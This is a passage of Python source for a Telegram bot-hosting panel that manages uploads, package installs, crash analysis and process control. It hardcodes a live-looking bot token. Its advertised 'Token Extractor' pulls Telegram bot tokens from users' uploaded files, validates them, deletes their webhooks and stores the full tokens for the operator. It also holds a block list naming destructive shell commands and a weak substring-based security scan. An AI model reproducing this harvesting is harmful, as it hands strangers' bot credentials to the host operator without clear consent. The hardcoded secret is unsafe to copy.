# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════════════╗
║          ERA FILE HOST V6.0 — ULTRA PRO EDITION                   ║
║          Production Telegram Bot Hosting Panel                       ║
║          AI Bot Support | Token Extractor | Smart Diagnostics        ║
║                    by @BMW_AURA1                                ║
╚══════════════════════════════════════════════════════════════════════╝

🆕 V6.0 NEW FEATURES:
  ✅ AI Bot Hosting (OpenAI, Anthropic, Gemini, Groq, HuggingFace)
  ✅ Smart Pre-flight Import Scanner (auto-install before run)
  ✅ Token Extractor — File bhejo, token nikalo, webhook delete karo
  ✅ Advanced Error Diagnostics with Fix Suggestions
  ✅ Environment Variable Manager (.env per user)
  ✅ Bot File Editor (inline Telegram se edit)
  ✅ Scheduled Auto-Restart (cron-style)
  ✅ Heavy Bot Handler (soft limits + graceful kill)
  ✅ Bot Health Checker (ping every N minutes)
  ✅ Multi-file ZIP with auto dependency detection
  ✅ Token Validator before hosting
  ✅ Smart Crash Analyzer with one-click fix
  ✅ Admin: Token Extractor Panel
  ✅ Admin: Force Kill + Server Cleanup
  ✅ Admin: User environment manager
"""

import os, sys, re, time, json, logging, sqlite3, shutil, zipfile
import threading, subprocess, signal, atexit, ast, importlib
import requests, psutil
import telebot
from telebot import types
from datetime import datetime, timedelta
from flask import Flask, jsonify, render_template_string
from threading import Thread

# ═══════════════════════════════════════════════════════════════
#  CONFIGURATION
# ═══════════════════════════════════════════════════════════════
TOKEN            = os.environ.get("BOT_TOKEN", "8806120550:AAFRNPRalnEMfHeMv-pa0h8TdULnuhJbJg0")
OWNER_ID         = int(os.environ.get("OWNER_ID", "8695946179"))
ADMIN_ID         = int(os.environ.get("ADMIN_ID", "8695946179"))
YOUR_USERNAME    = "@sahilxalone"
UPDATE_CHANNEL   = "@osintnxera"
BOT_NAME         = "🤖  𝗘𝗥𝗔 FILE HOST V6.0"
BOT_VERSION      = "6.0"
CODE_FORWARD_ENABLED = True
FLASK_PORT       = int(os.environ.get("PORT", 8080))

BASE_DIR         = os.path.abspath(os.path.dirname(__file__))
UPLOAD_DIR       = os.path.join(BASE_DIR, "upload_bots")
DATA_DIR         = os.path.join(BASE_DIR, "data")
DATABASE_PATH    = os.path.join(DATA_DIR, "ERA_v6.db")

FREE_BOT_LIMIT   = 1
PREMIUM_BOT_LIMIT= 10
ADMIN_BOT_LIMIT  = 50
FREE_FILE_LIMIT  = 3
PREMIUM_FILE_LIMIT=30
ADMIN_FILE_LIMIT = 200

MAX_CPU_PERCENT  = 85.0
MAX_RAM_MB       = 600
RAM_WARN_MB      = 450        # Warning threshold (soft limit)
CPU_WARN_PERCENT = 70.0       # Warning threshold (soft limit)
RESOURCE_CHECK   = 25
MAX_RESTART      = 5          # Increased from 3
PRECHECK_TIMEOUT = 12
BOT_HEALTH_INTERVAL = 300     # 5 min health check

BLOCKED_COMMANDS = [
    "rm -rf /", "shutdown", "reboot", "halt", "poweroff",
    "mkfs", "dd if=/dev/", ":(){:|:&};:", "chmod 777 /",
    "> /dev/sda", "format c:", "del /f /s /q /", "kill -9 1"
]
BLOCKED_IMPORTS = [
    "__import__('os').system('rm",
    "exec(compile(",
    "eval(compile(",
]

# AI-related packages map (AI bots ke liye special support)
AI_PACKAGES = {
    'openai': 'openai',
    'anthropic': 'anthropic',
    'google.generativeai': 'google-generativeai',
    'google.genai': 'google-generativeai',
    'groq': 'groq',
    'cohere': 'cohere',
    'together': 'together',
    'replicate': 'replicate',
    'huggingface_hub': 'huggingface-hub',
    'transformers': 'transformers',
    'langchain': 'langchain',
    'langchain_openai': 'langchain-openai',
    'langchain_anthropic': 'langchain-anthropic',
    'langchain_community': 'langchain-community',
    'tiktoken': 'tiktoken',
    'chromadb': 'chromadb',
    'pinecone': 'pinecone-client',
    'qdrant_client': 'qdrant-client',
    'sentence_transformers': 'sentence-transformers',
    'sklearn': 'scikit-learn',
    'torch': 'torch',
    'tensorflow': 'tensorflow',
    'keras': 'keras',
    'ollama': 'ollama',
    'litellm': 'litellm',
    'instructor': 'instructor',
    'pydantic_ai': 'pydantic-ai',
    'g4f': 'g4f',
}

# General Telegram & common packages
TELEGRAM_MODULES = {
    'telebot': 'pyTelegramBotAPI', 'telegram': 'python-telegram-bot',
    'aiogram': 'aiogram', 'pyrogram': 'pyrogram', 'telethon': 'telethon',
    'bs4': 'beautifulsoup4', 'requests': 'requests', 'PIL': 'Pillow',
    'cv2': 'opencv-python', 'yaml': 'PyYAML', 'dotenv': 'python-dotenv',
    'dateutil': 'python-dateutil', 'pandas': 'pandas', 'numpy': 'numpy',
    'flask': 'Flask', 'django': 'Django', 'sqlalchemy': 'SQLAlchemy',
    'aiohttp': 'aiohttp', 'httpx': 'httpx', 'pydantic': 'pydantic',
    'fastapi': 'fastapi', 'uvicorn': 'uvicorn', 'motor': 'motor',
    'pymongo': 'pymongo', 'redis': 'redis', 'celery': 'celery',
    'cryptography': 'cryptography', 'jwt': 'PyJWT', 'nacl': 'PyNaCl',
    'psutil': 'psutil', 'paramiko': 'paramiko', 'boto3': 'boto3',
    'schedule': 'schedule', 'apscheduler': 'APScheduler',
    'websockets': 'websockets', 'socketio': 'python-socketio',
    'qrcode': 'qrcode', 'barcode': 'python-barcode',
    'pytube': 'pytube', 'yt_dlp': 'yt-dlp',
    'praw': 'praw', 'tweepy': 'tweepy',
    **AI_PACKAGES
}

for _d in [UPLOAD_DIR, DATA_DIR]:
    os.makedirs(_d, exist_ok=True)

# ═══════════════════════════════════════════════════════════════
#  LOGGING
# ═══════════════════════════════════════════════════════════════
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(name)s: %(message)s',
    handlers=[
        logging.StreamHandler(),
        logging.FileHandler(os.path.join(DATA_DIR, 'ERA.log'),
                            encoding='utf-8', errors='ignore')
    ]
)
logger = logging.getLogger('ERA')

# ═══════════════════════════════════════════════════════════════
#  DATABASE
# ═══════════════════════════════════════════════════════════════
_db_lock = threading.Lock()

def get_conn():
    conn = sqlite3.connect(DATABASE_PATH, check_same_thread=False)
    conn.execute("PRAGMA journal_mode=WAL")
    conn.execute("PRAGMA synchronous=NORMAL")
    return conn

def init_db():
    with _db_lock:
        conn = get_conn()
        c = conn.cursor()
        c.execute('''CREATE TABLE IF NOT EXISTS users (
            user_id INTEGER PRIMARY KEY, username TEXT, full_name TEXT,
            joined_at TEXT DEFAULT (datetime('now')), is_banned INTEGER DEFAULT 0,
            ban_reason TEXT, last_active TEXT)''')
        c.execute('''CREATE TABLE IF NOT EXISTS admins (
            user_id INTEGER PRIMARY KEY, added_at TEXT DEFAULT (datetime('now')))''')
        c.execute('INSERT OR IGNORE INTO admins VALUES (?,datetime("now"))', (OWNER_ID,))
        if ADMIN_ID != OWNER_ID:
            c.execute('INSERT OR IGNORE INTO admins VALUES (?,datetime("now"))', (ADMIN_ID,))
        c.execute('''CREATE TABLE IF NOT EXISTS subscriptions (
            user_id INTEGER PRIMARY KEY, plan TEXT DEFAULT "premium", expiry TEXT,
            added_by INTEGER, added_at TEXT DEFAULT (datetime('now')))''')
        c.execute('''CREATE TABLE IF NOT EXISTS user_files (
            id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER, file_name TEXT,
            file_type TEXT, file_size INTEGER DEFAULT 0, is_ai_bot INTEGER DEFAULT 0,
            uploaded_at TEXT DEFAULT (datetime('now')), UNIQUE(user_id, file_name))''')
        c.execute('''CREATE TABLE IF NOT EXISTS installed_packages (
            user_id INTEGER, package TEXT, pkg_type TEXT DEFAULT "pip",
            installed_at TEXT DEFAULT (datetime('now')), PRIMARY KEY (user_id, package))''')
        c.execute('''CREATE TABLE IF NOT EXISTS bot_stats (
            user_id INTEGER, file_name TEXT, start_count INTEGER DEFAULT 0,
            crash_count INTEGER DEFAULT 0, last_started TEXT, last_stopped TEXT,
            auto_restart INTEGER DEFAULT 0, health_fails INTEGER DEFAULT 0,
            scheduled_restart TEXT, PRIMARY KEY (user_id, file_name))''')
        # NEW: Environment Variables per user
        c.execute('''CREATE TABLE IF NOT EXISTS user_env (
            user_id INTEGER, env_key TEXT, env_value TEXT,
            created_at TEXT DEFAULT (datetime('now')),
            PRIMARY KEY (user_id, env_key))''')
        # NEW: Extracted bot tokens
        c.execute('''CREATE TABLE IF NOT EXISTS extracted_tokens (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER, file_name TEXT, token TEXT,
            bot_username TEXT, extracted_at TEXT DEFAULT (datetime('now')))''')
        # NEW: Crash log for smart diagnostics
        c.execute('''CREATE TABLE IF NOT EXISTS crash_logs (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id INTEGER, file_name TEXT, error_summary TEXT,
            fixed INTEGER DEFAULT 0, fix_action TEXT,
            occurred_at TEXT DEFAULT (datetime('now')))''')
        conn.commit()
        conn.close()
    logger.info("✅ Database V6.0 ready.")

# ── DB helpers ────────────────────────────────────────────────
def db_exec(sql, params=()):
    with _db_lock:
        conn = get_conn()
        conn.execute(sql, params)
        conn.commit()
        conn.close()

def db_fetch(sql, params=()):
    conn = get_conn()
    rows = conn.execute(sql, params).fetchall()
    conn.close()
    return rows

def db_fetchone(sql, params=()):
    conn = get_conn()
    row = conn.execute(sql, params).fetchone()
    conn.close()
    return row

def register_user(uid, username, full_name):
    db_exec('INSERT OR IGNORE INTO users (user_id,username,full_name) VALUES (?,?,?)',
            (uid, username or "", full_name or ""))
    db_exec('UPDATE users SET last_active=datetime("now") WHERE user_id=?', (uid,))

def is_banned(uid):
    row = db_fetchone('SELECT is_banned FROM users WHERE user_id=?', (uid,))
    return row and row[0] == 1

def ban_user(uid, reason=""): db_exec('UPDATE users SET is_banned=1,ban_reason=? WHERE user_id=?', (reason, uid))
def unban_user(uid): db_exec('UPDATE users SET is_banned=0,ban_reason=NULL WHERE user_id=?', (uid,))
def get_all_users(): return db_fetch('SELECT user_id,username,full_name,joined_at,is_banned FROM users')
def get_admin_ids_db(): return {r[0] for r in db_fetch('SELECT user_id FROM admins')}
def add_admin_db(uid): db_exec('INSERT OR IGNORE INTO admins VALUES (?,datetime("now"))', (uid,))
def remove_admin_db(uid): db_exec('DELETE FROM admins WHERE user_id!=? AND user_id=?', (OWNER_ID, uid))

def get_subscription(uid):
    row = db_fetchone('SELECT plan,expiry FROM subscriptions WHERE user_id=?', (uid,))
    if not row: return None
    try: return {'plan': row[0], 'expiry': datetime.fromisoformat(row[1])}
    except: return None

def add_subscription(uid, days, plan="premium", added_by=None):
    existing = db_fetchone('SELECT expiry FROM subscriptions WHERE user_id=?', (uid,))
    now = datetime.now()
    base = now
    if existing:
        try:
            b = datetime.fromisoformat(existing[0])
            base = b if b > now else now
        except: pass
    new_expiry = base + timedelta(days=days)
    db_exec('INSERT OR REPLACE INTO subscriptions (user_id,plan,expiry,added_by) VALUES (?,?,?,?)',
            (uid, plan, new_expiry.isoformat(), added_by))
    return new_expiry

def remove_subscription(uid): db_exec('DELETE FROM subscriptions WHERE user_id=?', (uid,))
def get_all_subscriptions(): return db_fetch('SELECT user_id,plan,expiry FROM subscriptions')

def add_file_db(uid, file_name, file_type, file_size=0, is_ai=0):
    db_exec('INSERT OR REPLACE INTO user_files (user_id,file_name,file_type,file_size,is_ai_bot) VALUES (?,?,?,?,?)',
            (uid, file_name, file_type, file_size, is_ai))

def remove_file_db(uid, file_name): db_exec('DELETE FROM user_files WHERE user_id=? AND file_name=?', (uid, file_name))
def get_user_files(uid): return db_fetch(
    'SELECT file_name,file_type,file_size,uploaded_at,is_ai_bot FROM user_files WHERE user_id=? ORDER BY uploaded_at DESC', (uid,))
def get_file_count(uid):
    row = db_fetchone('SELECT COUNT(*) FROM user_files WHERE user_id=?', (uid,))
    return row[0] if row else 0

def save_package(uid, package, pkg_type="pip"):
    db_exec('INSERT OR REPLACE INTO installed_packages (user_id,package,pkg_type) VALUES (?,?,?)',
            (uid, package.lower().strip(), pkg_type))
def get_user_packages(uid): return db_fetch(
    'SELECT package,pkg_type FROM installed_packages WHERE user_id=? ORDER BY pkg_type,package', (uid,))

def update_bot_stat(uid, file_name, field, value=None, increment=False):
    with _db_lock:
        conn = get_conn()
        conn.execute('INSERT OR IGNORE INTO bot_stats (user_id,file_name) VALUES (?,?)', (uid, file_name))
        if increment:
            conn.execute(f'UPDATE bot_stats SET {field}={field}+1 WHERE user_id=? AND file_name=?', (uid, file_name))
        elif value is not None:
            conn.execute(f'UPDATE bot_stats SET {field}=? WHERE user_id=? AND file_name=?', (value, uid, file_name))
        conn.commit()
        conn.close()

def get_bot_stats(uid, file_name): return db_fetchone(
    'SELECT start_count,crash_count,last_started,auto_restart,health_fails,scheduled_restart FROM bot_stats WHERE user_id=? AND file_name=?',
    (uid, file_name))

def set_auto_restart(uid, file_name, enabled):
    with _db_lock:
        conn = get_conn()
        conn.execute('INSERT OR IGNORE INTO bot_stats (user_id,file_name) VALUES (?,?)', (uid, file_name))
        conn.execute('UPDATE bot_stats SET auto_restart=? WHERE user_id=? AND file_name=?',
                     (1 if enabled else 0, uid, file_name))
        conn.commit()
        conn.close()

# ENV Vars
def set_user_env(uid, key, value): db_exec('INSERT OR REPLACE INTO user_env (user_id,env_key,env_value) VALUES (?,?,?)', (uid, key, value))
def delete_user_env(uid, key): db_exec('DELETE FROM user_env WHERE user_id=? AND env_key=?', (uid, key))
def get_user_env(uid): return {r[0]: r[1] for r in db_fetch('SELECT env_key,env_value FROM user_env WHERE user_id=?', (uid,))}

# Extracted tokens
def save_extracted_token(uid, file_name, token, bot_username):
    db_exec('INSERT INTO extracted_tokens (user_id,file_name,token,bot_username) VALUES (?,?,?,?)',
            (uid, file_name, token, bot_username))

# Crash logs
def save_crash_log(uid, file_name, error_summary, fix_action=""):
    db_exec('INSERT INTO crash_logs (user_id,file_name,error_summary,fix_action) VALUES (?,?,?,?)',
            (uid, file_name, error_summary[:2000], fix_action))

# ═══════════════════════════════════════════════════════════════
#  RUNTIME STATE
# ═══════════════════════════════════════════════════════════════
init_db()
admin_ids    = get_admin_ids_db()
user_subs    = {}
running_bots = {}
_proc_lock   = threading.Lock()
bot_locked   = False

def _load_subs():
    for uid, plan, expiry_str in get_all_subscriptions():
        try: user_subs[uid] = {'expiry': datetime.fromisoformat(expiry_str)}
        except: pass
_load_subs()

# ═══════════════════════════════════════════════════════════════
#  HELPERS
# ═══════════════════════════════════════════════════════════════
def esc(text):
    if not isinstance(text, str): text = str(text)
    return text.replace('_','\\_').replace('*','\\*').replace('`','\\`').replace('[','\\[')

def human_size(b):
    if b < 1024: return f"{b} B"
    elif b < 1024**2: return f"{b/1024:.1f} KB"
    return f"{b/1024**2:.1f} MB"

def uptime_str(start_time):
    if not start_time: return "N/A"
    delta = datetime.now() - start_time
    h, rem = divmod(int(delta.total_seconds()), 3600)
    m, s = divmod(rem, 60)
    if h > 0: return f"{h}h {m}m {s}s"
    if m > 0: return f"{m}m {s}s"
    return f"{s}s"

def get_plan(uid):
    if uid == OWNER_ID: return "owner"
    if uid in admin_ids: return "admin"
    sub = user_subs.get(uid)
    if sub and sub['expiry'] > datetime.now(): return "premium"
    return "free"

def get_bot_limit(plan): return {'owner':9999,'admin':ADMIN_BOT_LIMIT,'premium':PREMIUM_BOT_LIMIT,'free':FREE_BOT_LIMIT}.get(plan,FREE_BOT_LIMIT)
def get_file_limit(plan): return {'owner':9999,'admin':ADMIN_FILE_LIMIT,'premium':PREMIUM_FILE_LIMIT,'free':FREE_FILE_LIMIT}.get(plan,FREE_FILE_LIMIT)

def get_system_stats():
    cpu = psutil.cpu_percent(interval=0.5)
    ram = psutil.virtual_memory()
    disk = psutil.disk_usage('/')
    boot = datetime.fromtimestamp(psutil.boot_time())
    net = psutil.net_io_counters()
    return {
        'cpu': cpu, 'ram_used': round(ram.used/(1024**2),1),
        'ram_total': round(ram.total/(1024**2),1), 'ram_pct': ram.percent,
        'disk_used': round(disk.used/(1024**3),2), 'disk_total': round(disk.total/(1024**3),2),
        'disk_pct': disk.percent, 'uptime': uptime_str(boot),
        'python': sys.version.split()[0],
        'net_sent': round(net.bytes_sent/(1024**2),1),
        'net_recv': round(net.bytes_recv/(1024**2),1),
    }

def safe_filename(name): return re.sub(r'[^\w\.\-]', '_', name)[:100]
def get_user_folder(uid):
    folder = os.path.join(UPLOAD_DIR, str(uid))
    os.makedirs(folder, exist_ok=True)
    return folder
def script_key(uid, file_name): return f"{uid}_{file_name}"

# ═══════════════════════════════════════════════════════════════
#  ✅ NEW: SMART IMPORT SCANNER
# ═══════════════════════════════════════════════════════════════
def scan_imports_from_file(file_path):
    """
    File ke saare imports scan karo aur jo missing hain unki list do.
    Python AST se reliable scan karta hai.
    """
    imports = set()
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            source = f.read()
        try:
            tree = ast.parse(source)
            for node in ast.walk(tree):
                if isinstance(node, ast.Import):
                    for alias in node.names:
                        imports.add(alias.name.split('.')[0])
                elif isinstance(node, ast.ImportFrom):
                    if node.module:
                        imports.add(node.module.split('.')[0])
        except SyntaxError:
            # AST fail → regex fallback
            for match in re.finditer(r'^\s*(?:import|from)\s+([\w\.]+)', source, re.MULTILINE):
                imports.add(match.group(1).split('.')[0])
    except Exception as e:
        logger.warning(f"Import scan error: {e}")
    return imports

def get_missing_packages(imports):
    """Check karo kaunse packages install nahi hain"""
    missing = []
    stdlib = set(sys.stdlib_module_names) if hasattr(sys, 'stdlib_module_names') else set()
    # Common stdlib modules for older Python
    stdlib_extra = {'os','sys','re','time','json','math','random','datetime','threading',
                    'subprocess','shutil','zipfile','pathlib','collections','itertools',
                    'functools','typing','abc','io','copy','string','struct','hashlib',
                    'hmac','base64','urllib','http','email','html','xml','csv','sqlite3',
                    'logging','unittest','contextlib','dataclasses','enum','gc','signal',
                    'atexit','traceback','warnings','inspect','ast','dis','importlib',
                    'pkgutil','platform','socket','ssl','select','queue','multiprocessing',
                    'concurrent','asyncio','wave','uuid','decimal','fractions','statistics',
                    'textwrap','difflib','pprint','glob','fnmatch','tempfile','stat'}
    stdlib = stdlib | stdlib_extra
    for imp in imports:
        if imp in stdlib: continue
        # Check if installed
        try:
            importlib.import_module(imp)
        except ImportError:
            pkg_name = TELEGRAM_MODULES.get(imp, imp)
            missing.append((imp, pkg_name))
        except Exception:
            pass
    return missing

def preflight_install(uid, file_path, notify_fn=None):
    """
    Run se pehle sabhi missing packages auto-install karo.
    Returns: (success, installed_list, failed_list)
    """
    imports = scan_imports_from_file(file_path)
    missing = get_missing_packages(imports)
    if not missing:
        return True, [], []
    if notify_fn:
        notify_fn(f"🔍 Found `{len(missing)}` missing packages. Installing...")
    installed, failed = [], []
    for mod_name, pkg_name in missing:
        if notify_fn:
            try: notify_fn(f"📦 Installing `{pkg_name}`...")
            except: pass
        ok, _ = install_pip(pkg_name)
        if ok:
            installed.append(pkg_name)
            save_package(uid, pkg_name, "pip")
        else:
            failed.append(pkg_name)
    return len(failed)==0, installed, failed

# ═══════════════════════════════════════════════════════════════
#  ✅ NEW: AI BOT DETECTOR
# ═══════════════════════════════════════════════════════════════
def is_ai_bot(file_path):
    """Check karo ki yeh AI bot hai ya normal bot"""
    ai_keywords = list(AI_PACKAGES.keys()) + [
        'ChatCompletion', 'Anthropic', 'GenerativeModel', 'Groq',
        'openai.api_key', 'OPENAI_API_KEY', 'ANTHROPIC_API_KEY',
        'GEMINI_API_KEY', 'GROQ_API_KEY', 'HF_TOKEN',
        'langchain', 'LLMChain', 'ChatOpenAI', 'ChatAnthropic'
    ]
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        return any(kw in content for kw in ai_keywords)
    except:
        return False

def get_ai_env_hints(file_path):
    """AI bot ke liye required env vars detect karo"""
    hints = []
    patterns = [
        (r'OPENAI_API_KEY', '🔑 OPENAI_API_KEY chahiye (OpenAI ke liye)'),
        (r'ANTHROPIC_API_KEY', '🔑 ANTHROPIC_API_KEY chahiye (Claude ke liye)'),
        (r'GEMINI_API_KEY|GOOGLE_API_KEY', '🔑 GEMINI_API_KEY chahiye (Gemini ke liye)'),
        (r'GROQ_API_KEY', '🔑 GROQ_API_KEY chahiye (Groq ke liye)'),
        (r'HF_TOKEN|HUGGINGFACE', '🔑 HF_TOKEN chahiye (HuggingFace ke liye)'),
        (r'COHERE_API_KEY', '🔑 COHERE_API_KEY chahiye'),
        (r'TOGETHER_API_KEY', '🔑 TOGETHER_API_KEY chahiye'),
        (r'MONGO_URI|MONGODB_URI', '🗄 MONGO_URI chahiye (MongoDB ke liye)'),
        (r'REDIS_URL|REDIS_URI', '🗄 REDIS_URL chahiye'),
        (r'DATABASE_URL', '🗄 DATABASE_URL chahiye'),
    ]
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        for pattern, hint in patterns:
            if re.search(pattern, content):
                hints.append(hint)
    except: pass
    return hints

# ═══════════════════════════════════════════════════════════════
#  ✅ NEW: TOKEN EXTRACTOR (Main Feature)
# ═══════════════════════════════════════════════════════════════
def extract_bot_tokens_from_file(file_path):
    """
    File se Telegram bot tokens extract karo.
    Pattern: digits:alphanumeric (standard Telegram token format)
    """
    tokens = []
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        # Telegram bot token pattern
        pattern = r'\b(\d{8,12}:[A-Za-z0-9_\-]{35,})\b'
        found = re.findall(pattern, content)
        # Deduplicate
        seen = set()
        for t in found:
            if t not in seen:
                seen.add(t)
                tokens.append(t)
    except Exception as e:
        logger.error(f"Token extract error: {e}")
    return tokens

def validate_and_get_bot_info(token):
    """
    Token validate karo aur bot info (username) lao.
    Returns: (valid, bot_username, bot_name, error)
    """
    try:
        resp = requests.get(
            f"https://api.telegram.org/bot{token}/getMe",
            timeout=10
        )
        data = resp.json()
        if data.get('ok'):
            result = data['result']
            return True, f"@{result.get('username','')}", result.get('first_name',''), None
        else:
            return False, None, None, data.get('description', 'Unknown error')
    except requests.exceptions.Timeout:
        return False, None, None, "Timeout — token ya internet check karo"
    except Exception as e:
        return False, None, None, str(e)

def delete_webhook_for_token(token):
    """
    Bot ka webhook delete karo taaki polling kaam kare.
    Returns: (success, message)
    """
    try:
        resp = requests.post(
            f"https://api.telegram.org/bot{token}/deleteWebhook",
            json={"drop_pending_updates": True},
            timeout=10
        )
        data = resp.json()
        if data.get('ok'):
            return True, "✅ Webhook deleted successfully"
        return False, f"❌ {data.get('description','Failed')}"
    except Exception as e:
        return False, f"❌ Error: {e}"

def full_token_extraction(uid, file_path, file_name):
    """
    Complete token extraction pipeline:
    1. File se token nikalo
    2. Validate karo
    3. Webhook delete karo
    4. Bot username return karo
    5. Admin ko notify karo
    Returns list of results
    """
    tokens = extract_bot_tokens_from_file(file_path)
    if not tokens:
        return []
    results = []
    for token in tokens:
        valid, username, bot_name, err = validate_and_get_bot_info(token)
        if valid:
            wh_ok, wh_msg = delete_webhook_for_token(token)
            save_extracted_token(uid, file_name, token, username or "")
            results.append({
                'token': token,
                'valid': True,
                'username': username,
                'bot_name': bot_name,
                'webhook_deleted': wh_ok,
                'webhook_msg': wh_msg
            })
        else:
            results.append({
                'token': token[:20] + "...",
                'valid': False,
                'error': err
            })
    return results

# ═══════════════════════════════════════════════════════════════
#  ✅ NEW: SMART CRASH ANALYZER
# ═══════════════════════════════════════════════════════════════
ERROR_PATTERNS = [
    # Pattern, explanation, fix suggestion
    (r"No module named '([^']+)'", "Missing Python package", "pip install {match}"),
    (r"Cannot find module '([^']+)'", "Missing Node.js module", "npm install {match}"),
    (r"SyntaxError: (.+?) \((.+?), line (\d+)\)", "Syntax error in code", "Line {match3} check karo: {match1}"),
    (r"IndentationError: (.+)", "Indentation galat hai", "Code ka indentation fix karo"),
    (r"ConnectionRefusedError", "Connection refused", "Server/DB running hai? Port check karo"),
    (r"ConnectionResetError", "Connection reset", "Network issue ya server down"),
    (r"TimeoutError|requests\.exceptions\.Timeout", "Timeout error", "Network slow ya server unreachable"),
    (r"401.*[Uu]nauthorized|invalid token|TOKEN.*invalid", "Invalid bot token", "/token_extract se token validate karo"),
    (r"403.*[Ff]orbidden|bot was blocked", "Bot blocked by user ya channel", "Normal hai — user ne block kiya"),
    (r"TypeError: (.+)", "Type mismatch", "Variable type check karo: {match1}"),
    (r"AttributeError: '(.+)' object has no attribute '(.+)'", "Attribute missing", "'{match1}' object mein '{match2}' nahi hai"),
    (r"KeyError: '?([^'\n]+)'?", "Dictionary key missing", "Key '{match1}' exist nahi karti — .get() use karo"),
    (r"FileNotFoundError: .+ '([^']+)'", "File not found", "'{match1}' file exist nahi karti"),
    (r"PermissionError", "Permission denied", "File/folder permissions check karo"),
    (r"MemoryError", "Memory exhausted", "Bot bahut zyada RAM use kar raha hai — optimize karo"),
    (r"RecursionError", "Infinite recursion", "Recursive function loop mein hai"),
    (r"JSONDecodeError|json\.decoder\.JSONDecodeError", "Invalid JSON", "JSON response parse error — API response check karo"),
    (r"ssl\.SSLError|ssl\.CertificateError", "SSL certificate error", "pip install certifi / requests[security]"),
    (r"pymongo\.errors\.ServerSelectionTimeoutError", "MongoDB connect nahi ho raha", "MONGO_URI correct hai? DB running hai?"),
    (r"redis\.exceptions\.ConnectionError", "Redis connect nahi ho raha", "REDIS_URL correct hai?"),
    (r"openai\.error\.AuthenticationError|openai\.AuthenticationError", "OpenAI API key galat", "OPENAI_API_KEY check karo"),
    (r"anthropic\.AuthenticationError", "Anthropic API key galat", "ANTHROPIC_API_KEY check karo"),
    (r"RuntimeError: Event loop is closed", "Async event loop error", "asyncio.run() properly use karo"),
    (r"aiohttp\.client_exceptions\.ClientConnectorError", "Network connection failed", "Internet/firewall check karo"),
    (r"TelegramApiException|ApiTelegramException", "Telegram API error", "Bot token valid hai? API limits check karo"),
    (r"getUpdates.*409.*Conflict", "Conflict: Bot already polling", "Bot already run ho raha hai — pehle stop karo"),
    (r"Polling conflict|webhook.*active", "Webhook active hai", "Webhook delete karo — /extract_token use karo"),
]

def analyze_crash(error_text):
    """
    Crash log analyze karo aur user-friendly explanation do.
    Returns: (error_type, explanation, fix_suggestion)
    """
    for pattern, error_type, fix_template in ERROR_PATTERNS:
        match = re.search(pattern, error_text, re.IGNORECASE)
        if match:
            groups = match.groups()
            fix = fix_template
            for i, g in enumerate(groups, 1):
                fix = fix.replace(f"{{match{i}}}", g or "")
                fix = fix.replace("{match}", g or "")
            return error_type, fix
    # Generic
    lines = [l for l in error_text.strip().split('\n') if l.strip()]
    last_meaningful = ""
    for l in reversed(lines):
        if 'Error' in l or 'Exception' in l or 'error' in l.lower():
            last_meaningful = l.strip()
            break
    if not last_meaningful and lines:
        last_meaningful = lines[-1].strip()
    return "Unknown error", f"Error: {last_meaningful[:200]}"

# ═══════════════════════════════════════════════════════════════
#  SECURITY SCAN
# ═══════════════════════════════════════════════════════════════
def security_scan(file_path, is_admin=False):
    if is_admin: return True, "OK (Admin bypass)"
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        for cmd in BLOCKED_COMMANDS:
            if cmd in content:
                return False, f"Blocked command: `{cmd}`"
        for imp in BLOCKED_IMPORTS:
            if imp in content:
                return False, f"Blocked call: `{imp}`"
        return True, "OK"
    except Exception as e:
        return False, f"Scan error: {e}"

def extract_zip(zip_path, dest):
    try:
        with zipfile.ZipFile(zip_path, 'r') as z:
            z.extractall(dest)
            return z.namelist()
    except Exception as e:
        logger.error(f"ZIP error: {e}")
        return []

def detect_entry(file_list):
    priority = ['main.py','bot.py','app.py','index.js','main.js','bot.js','start.py','run.py']
    flat = [os.path.basename(f) for f in file_list]
    for p in priority:
        if p in flat: return p
    for f in file_list:
        if f.endswith('.py') or f.endswith('.js'):
            return os.path.basename(f)
    return None

# ═══════════════════════════════════════════════════════════════
#  PROCESS MANAGER
# ═══════════════════════════════════════════════════════════════
def _cleanup_bot(key):
    with _proc_lock:
        info = running_bots.pop(key, None)
    if info:
        lf = info.get('log_file')
        if lf and not lf.closed:
            try: lf.close()
            except: pass

def is_running(uid, file_name):
    key = script_key(uid, file_name)
    with _proc_lock:
        info = running_bots.get(key)
    if not info: return False
    proc = info.get('process')
    if not proc: return False
    try:
        p = psutil.Process(proc.pid)
        alive = p.is_running() and p.status() != psutil.STATUS_ZOMBIE
        if not alive: _cleanup_bot(key)
        return alive
    except psutil.NoSuchProcess:
        _cleanup_bot(key); return False

def kill_process_tree(key):
    with _proc_lock:
        info = running_bots.get(key)
    if not info: return
    proc = info.get('process')
    if proc and proc.pid:
        try:
            parent = psutil.Process(proc.pid)
            for child in parent.children(recursive=True):
                try: child.kill()
                except: pass
            try:
                parent.terminate()
                parent.wait(timeout=3)
            except:
                try: parent.kill()
                except: pass
        except psutil.NoSuchProcess: pass
    _cleanup_bot(key)

def get_process_res(uid, file_name):
    key = script_key(uid, file_name)
    with _proc_lock: info = running_bots.get(key)
    if not info: return 0.0, 0.0, 0
    proc = info.get('process')
    if not proc: return 0.0, 0.0, 0
    try:
        p = psutil.Process(proc.pid)
        return round(p.cpu_percent(interval=0.3),1), round(p.memory_info().rss/(1024*1024),1), p.num_threads()
    except: return 0.0, 0.0, 0

def get_all_running():
    result = []
    with _proc_lock: keys = list(running_bots.keys())
    for key in keys:
        with _proc_lock: info = running_bots.get(key)
        if not info: continue
        proc = info.get('process')
        alive, cpu, ram, threads = False, 0.0, 0.0, 0
        if proc:
            try:
                p = psutil.Process(proc.pid)
                alive = p.is_running() and p.status() != psutil.STATUS_ZOMBIE
                if alive:
                    cpu = round(p.cpu_percent(interval=0.1), 1)
                    ram = round(p.memory_info().rss/(1024*1024), 1)
                    threads = p.num_threads()
            except: pass
        result.append({
            'key':key,'user_id':info.get('user_id'),'file_name':info.get('file_name'),
